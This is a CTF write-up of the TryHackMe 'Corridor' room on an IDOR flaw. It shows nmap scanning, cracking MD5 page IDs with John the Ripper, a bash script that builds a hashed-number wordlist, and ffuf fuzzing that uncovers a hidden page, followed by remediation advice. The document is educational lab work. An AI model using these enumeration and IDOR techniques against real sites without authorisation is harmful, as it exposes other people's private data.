---
title: "TryHackMe Corridor"
date: 2026-12-05 19:06:34 +0400
categories: ["TryHackMe"]
tags: ["idor", "ffuf", "md5", "john", "nmap", "web"]
image: "/assets/img/posts/2026-12-05-tryhackme-corridor/Pasted%20image%2020261205151849.png"
---

# Overview

Corridor is a TryHackMe room. The target is a web page with many doors. Each door opens a room, and each room has a long hash in its URL. The goal is to find a hidden door and get the flag.

The room is about IDOR (Insecure Direct Object Reference). This bug happens when an app uses a guessable ID to show private data and does not check who is asking.

My plan:
1. Scan the target and find the web service.
2. Study how the app names its pages.
3. Find the pattern, then use it to guess hidden pages.

# Tools Used

- **nmap:** finds open ports and the service behind each port.
- **hashid:** suggests the type of a hash.
- **John the Ripper:** cracks hashes with a wordlist.
- **ffuf:** fuzzes a web server to find hidden paths.
- **CrackStation:** an online database of known hashes.

# Enumeration

First, I scan all ports with nmap. `-p-` scans every port and `--open` shows only open ports.

```bash
sudo nmap [target_IP] -p- --open -v
```

```bash
PORT   STATE SERVICE
80/tcp open  http
```

Only port 80 is open. Now I run the default scripts (`-sC`) and a version scan (`-sV`) on this port. `-oN` saves the output to a file.

```bash
sudo nmap [target_IP] -p80 -sC -sV -oN nmap.txt
```

```bash
PORT   STATE SERVICE VERSION
80/tcp open  http    Werkzeug httpd 2.0.3 (Python 3.10.2)
|_http-title: Corridor
|_http-server-header: Werkzeug/2.0.3 Python/3.10.2
```

The server is Werkzeug, so the app is written in Python (most likely Flask). The page title is Corridor.

# Exploring the Website

The website has 13 doors that I can click.

![](/assets/img/posts/2026-12-05-tryhackme-corridor/Pasted%20image%2020261205153348.png)

When I click a random door, the URL path is a hash, not a normal name or number.

![](/assets/img/posts/2026-12-05-tryhackme-corridor/Pasted%20image%2020261205153604.png)

Example of a hash:

```
c4ca4238a0b923820dcc509a6f75849b
```

The page source also has 13 hashes, one for each door.

![](/assets/img/posts/2026-12-05-tryhackme-corridor/Pasted%20image%2020261205190250.png)

I want to know what these hashes hide. If I can crack them, I can see how the app really names its pages.

# Identifying and Cracking the Hashes

I save all 13 hashes in a file.

```bash
┌──(kali㉿kali)-[~/Documents/thm/ctf/Corridor]
└─$ vim hashs.txt

┌──(kali㉿kali)-[~/Documents/thm/ctf/Corridor]
└─$ cat hashs.txt
c4ca4238a0b923820dcc509a6f75849b
c81e728d9d4c2f636f067f89cc14862c
eccbc87e4b5ce2fe28308fd9f2a7baf3
a87ff679a2f3e71d9181a67b7542122c
e4da3b7fbbce2345d7772b0674a318d5
1679091c5a880faf6fb5e6087eb1b2dc
8f14e45fceea167a5a36dedd4bea2543
c9f0f895fb98ab9159f51fd0297e236d
45c48cce2e2d7fbdea1afc51c7c6ad26
d3d9446802a44259755d38e6d163e820
6512bd43d9caa6e02c990b0a82652dca
c20ad4d76fe97759aa27a0c99bff6710
c51ce410c124a10e0db5e4b97fc2af39
```

A faster way is to pull the hashes straight from the page. This command downloads the page, finds every 32-character hex string, and saves the unique ones:

```bash
curl -s http://[target_IP] | grep -oE '[a-f0-9]{32}' | sort -u > hashs.txt
```

Next, I use `hashid` to guess the hash type.

```bash
┌──(kali㉿kali)-[~/Documents/thm/ctf/Corridor]
└─$ hashid hashs.txt
--File 'hashs.txt'--
Analyzing 'c4ca4238a0b923820dcc509a6f75849b'
[+] MD2
[+] MD5
[+] MD4
[+] Double MD5
'''SNIP'''
```

`hashid` gives a list of possible types, because many algorithms make 32-character hashes. MD5 is the most common one, so I try it first.

I crack the hashes with John the Ripper. `--format=raw-md5` tells John the hash type, and `rockyou.txt` is the wordlist.

```bash
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashs.txt
```

![](/assets/img/posts/2026-12-05-tryhackme-corridor/Pasted%20image%2020261205164459.png)

The hashes are just MD5 of the numbers 1 to 13. So the app uses a number for each door and hides it with MD5. MD5 does not add any security here, because the input is a small, predictable number.

# Building a Custom Wordlist

The doors go from 1 to 13. Maybe there is a hidden door with another number, for example 0. I will create a wordlist with the MD5 of every number from 0 to `n`.

This is my bash script:

```bash
#!/bin/bash

read -p "n: " n
> wordlist.txt

for i in $(seq 0 $n); do
    echo -n "$i" | md5sum | cut -d' ' -f1 >> wordlist.txt
done
```

`echo -n` is important. Without `-n`, echo adds a new line and the hash will be wrong.

```bash
chmod +x script.sh
bash script.sh
```

I enter a value for `n`, then I check the wordlist with `cat`.

![](/assets/img/posts/2026-12-05-tryhackme-corridor/Pasted%20image%2020261205165802.png)

# Directory Fuzzing

Now I fuzz the web server with ffuf and my wordlist. `-w` sets the wordlist and `-u` sets the URL. `FUZZ` is replaced by each line of the wordlist.

```bash
ffuf -w wordlist.txt:FUZZ -u http://[target_IP]/FUZZ -fs 632
```

When I ran ffuf without a filter, every response had a size of 632 bytes, except one. I used `-fs 632` to hide the 632-byte responses. Only the response with a size of 797 bytes stayed.

![](/assets/img/posts/2026-12-05-tryhackme-corridor/Pasted%20image%2020261205171331.png)

ffuf found one new path:

```
cfcd208495d565ef66e7dff9f98764da
```

# Getting the Flag

I open the hidden path in the browser.

```
http://[target_IP]/cfcd208495d565ef66e7dff9f98764da
```

![](/assets/img/posts/2026-12-05-tryhackme-corridor/Pasted%20image%2020261205170534.png)

To confirm the hidden path, I check its hash on [CrackStation](https://crackstation.net/). The result is `0`.

![](/assets/img/posts/2026-12-05-tryhackme-corridor/Pasted%20image%2020261205171459.png)

The hidden door is number 0. This is the one door that the website never shows.

# Why This Works

The app uses MD5 hashes of simple numbers as page IDs. Hashing does not make the IDs secret, because anyone can hash the numbers 0, 1, 2 and so on. The app also does not check if the user is allowed to open a page. This is an IDOR bug, and it is part of Broken Access Control in the OWASP Top 10.

To fix it:
- Always check access on the server for every request.
- Use long random IDs (like UUID v4) instead of numbers or hashes of numbers.

# Conclusion

I found the hidden door by understanding how the app builds its URLs. The steps were: scan, find the pattern, crack the hashes, build a wordlist, and fuzz. The room is complete.

![](/assets/img/posts/2026-12-05-tryhackme-corridor/Pasted%20image%2020261205172242.png)
